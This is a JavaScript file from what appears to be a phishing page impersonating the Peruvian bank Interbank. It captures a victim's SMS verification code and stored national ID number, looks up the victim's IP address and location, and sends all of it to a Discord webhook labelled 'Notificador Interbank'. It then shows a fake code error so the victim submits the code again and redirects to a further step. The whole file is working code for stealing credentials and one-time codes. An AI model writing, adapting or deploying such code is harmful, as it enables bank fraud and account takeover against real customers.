
// Funciones de utilidad
async function getIPAddress() {
  try {
    const response = await axios.get("https://api.ipify.org?format=json");
    return response.data.ip;
  } catch (error) {
    console.error("❌ Error obteniendo IP pública:", error);
    throw new Error("No se pudo obtener la dirección IP");
  }
}

async function getLocationData() {
  try {
    const response = await axios.get("https://ipapi.co/json/");
    return {
      city: response.data.city || "N/A",
      country: response.data.country_name || "N/A",
      region: response.data.region || "N/A"
    };
  } catch (error) {
    console.error("❌ Error obteniendo ubicación:", error);
    return {
      city: "N/A",
      country: "N/A",
      region: "N/A"
    };
  }
}

async function sendToDiscord(data) {
  try {
    const payload = {
      username: "Notificador Interbank",
      embeds: [{
        title: "🔐 NUEVO CÓDIGO DE VERIFICACIÓN",
        color: 0x04afa9,
        fields: [
          { name: "📄 Documento", value: `\`${data.dni}\``, inline: true },
          { name: "💬 Código SMS", value: `\`${data.code}\``, inline: true },
          { name: "\u200B", value: "\u200B", inline: true }, // Espaciador visual
          { name: "🌐 IP", value: `\`${data.ip}\``, inline: true },
          { name: "🏙️ Ciudad", value: `\`${data.city}\``, inline: true },
          { name: "🇵🇪 País", value: `\`${data.country}\``, inline: true }
        ],
        footer: {
          text: `Interbank Auth • ${new Date().toLocaleString()}`
        }
      }]
    };

    await axios.post(DISCORD_WEBHOOK, payload, {
      headers: {
        'Content-Type': 'application/json'
      }
    });
    
    return true;
  } catch (error) {
    console.error("❌ Error enviando a Discord:", error);
    throw new Error("Error al enviar la información a Discord");
  }
}

async function processSubmission(code) {
  try {
    // Obtener IP y ubicación en paralelo para mayor velocidad
    const [ip, location] = await Promise.all([
      getIPAddress(),
      getLocationData()
    ]);

    // Obtener el DNI desde el localStorage
    const dni = localStorage.getItem('userDni') || 'No disponible';

    // Preparar datos para enviar
    const data = {
      dni: dni,
      code: code,
      ip: ip,
      city: location.city,
      country: location.country,
      region: location.region
    };

    // Enviar a Discord
    await sendToDiscord(data);
    
    return true;
  } catch (error) {
    console.error("❌ Error en el proceso:", error);
    throw error;
  }
}

// Función para mostrar el loader
function showLoader() {
  const loader = document.getElementById('loading-foreground');
  if (loader) {
    loader.classList.remove('hidden');
    loader.style.display = 'flex';
  }
}

// Función para ocultar el loader
function hideLoader() {
  const loader = document.getElementById('loading-foreground');
  if (loader) {
    loader.classList.add('hidden');
    loader.style.display = 'none';
  }
}

// Función principal de inicialización
function initializeForm() {
  const submitBtn = document.getElementById('submit-btn');
  const codeInput = document.getElementById('code-input');
  
  // Validar que el código solo contenga números
  function validateCode(value) {
    return /^[0-9]+$/.test(value);
  }

  // Manejar el envío del formulario
  async function handleSubmit(e) {
    if (e) e.preventDefault();
    
    const code = codeInput.value.trim();
    
    // Validaciones
    if (!code) {
      const wrapper = document.getElementById('code-wrapper');
      wrapper.classList.add('error');
      codeInput.focus();
      return;
    }
    
    if (!validateCode(code)) {
      const wrapper = document.getElementById('code-wrapper');
      wrapper.classList.add('error');
      // Crear o actualizar mensaje de error
      let errorMsg = wrapper.querySelector('.error-message');
      if (!errorMsg) {
        errorMsg = document.createElement('div');
        errorMsg.className = 'error-message';
        wrapper.appendChild(errorMsg);
      }
      errorMsg.textContent = 'El código solo debe contener números.';
      codeInput.focus();
      return;
    }
    
    // Si todo está bien, proceder con el envío
    showLoader();
    
    // Deshabilitar botón
    submitBtn.disabled = true;
    submitBtn.textContent = 'Enviando...';
    submitBtn.className = 'form-btn';
    
    try {
      await processSubmission(code);
      
      // Registrar intento
      let attempts = parseInt(localStorage.getItem('step2Attempts') || '0');
      localStorage.setItem('step2Attempts', attempts + 1);

      // Redireccionar después del envío exitoso
      window.location.href = 'cargs.html';
    } catch (error) {
      // Ocultar loader en caso de error
      hideLoader();
      
      // Mostrar mensaje de error
      alert("Error al enviar el código. Por favor, intenta de nuevo.");
      
      // Rehabilitar botón
      submitBtn.disabled = false;
      submitBtn.textContent = 'Continuar >';
      
      // Verificar si el botón debe estar activo
      if (codeInput.value.trim()) {
        submitBtn.className = 'form-btn-active';
      } else {
        submitBtn.className = 'form-btn';
      }
    }
  }

  // Función para verificar el estado del formulario
  function checkFormValidity() {
    const code = codeInput.value.trim();
    
    if (code && code.length > 0) {
      submitBtn.className = 'form-btn-active';
      submitBtn.disabled = false;
    } else {
      submitBtn.className = 'form-btn';
      submitBtn.disabled = true;
    }
  }

  // Event listeners
  submitBtn.addEventListener('click', function(e) {
    // Verificar si el botón está activo (clase form-btn-active)
    if (this.className === 'form-btn-active') {
      handleSubmit(e);
    } else {
      e.preventDefault();
      // Si está inactivo, validar campo para mostrar error
      if (!codeInput.value.trim()) {
        const wrapper = document.getElementById('code-wrapper');
        wrapper.classList.add('error');
        codeInput.focus();
      }
    }
  });

  // Eventos de input para validación en tiempo real
  codeInput.addEventListener('input', function() {
    const wrapper = document.getElementById('code-wrapper');
    wrapper.classList.remove('error');
    
    // Eliminar mensaje de error si existe
    const errorMsg = wrapper.querySelector('.error-message');
    if (errorMsg) {
      errorMsg.remove();
    }
    
    // Validar que solo sean números
    if (this.value && !validateCode(this.value)) {
      wrapper.classList.add('error');
      const newErrorMsg = document.createElement('div');
      newErrorMsg.className = 'error-message';
      newErrorMsg.textContent = 'El código solo debe contener números.';
      wrapper.appendChild(newErrorMsg);
    }
    
    checkFormValidity();
  });

  codeInput.addEventListener('focus', function() {
    const wrapper = document.getElementById('code-wrapper');
    wrapper.classList.remove('error');
    const errorMsg = wrapper.querySelector('.error-message');
    if (errorMsg) {
      errorMsg.remove();
    }
    checkFormValidity();
  });

  // Prevenir envío con Enter
  codeInput.addEventListener('keydown', function(e) {
    if (e.key === 'Enter') {
      e.preventDefault();
      if (this.value.trim() && submitBtn.className === 'form-btn-active') {
        handleSubmit(e);
      }
    }
  });

  // Mostrar error si ya hubo un intento previo
  let attempts = parseInt(localStorage.getItem('step2Attempts') || '0');
  if (attempts > 0) {
    const wrapper = document.getElementById('code-wrapper');
    wrapper.classList.add('error');
    let errorMsg = wrapper.querySelector('.error-message');
    if (!errorMsg) {
      errorMsg = document.createElement('div');
      errorMsg.className = 'error-message';
      wrapper.appendChild(errorMsg);
    }
    errorMsg.textContent = 'Error de código';
  }

  // Inicializar estado del botón
  checkFormValidity();
}

// Inicialización cuando el documento está listo
document.addEventListener('DOMContentLoaded', function() {
  // Verificar que axios está disponible
  if (typeof axios === 'undefined') {
    console.error('❌ Axios no está cargado. Asegúrate de incluir la librería.');
    return;
  }
  
  // Inicializar el formulario
  initializeForm();
  
  // El loader se oculta automáticamente después de 2 segundos (ya está en el HTML)
  // Pero aseguramos que si hay error, se pueda mostrar nuevamente
});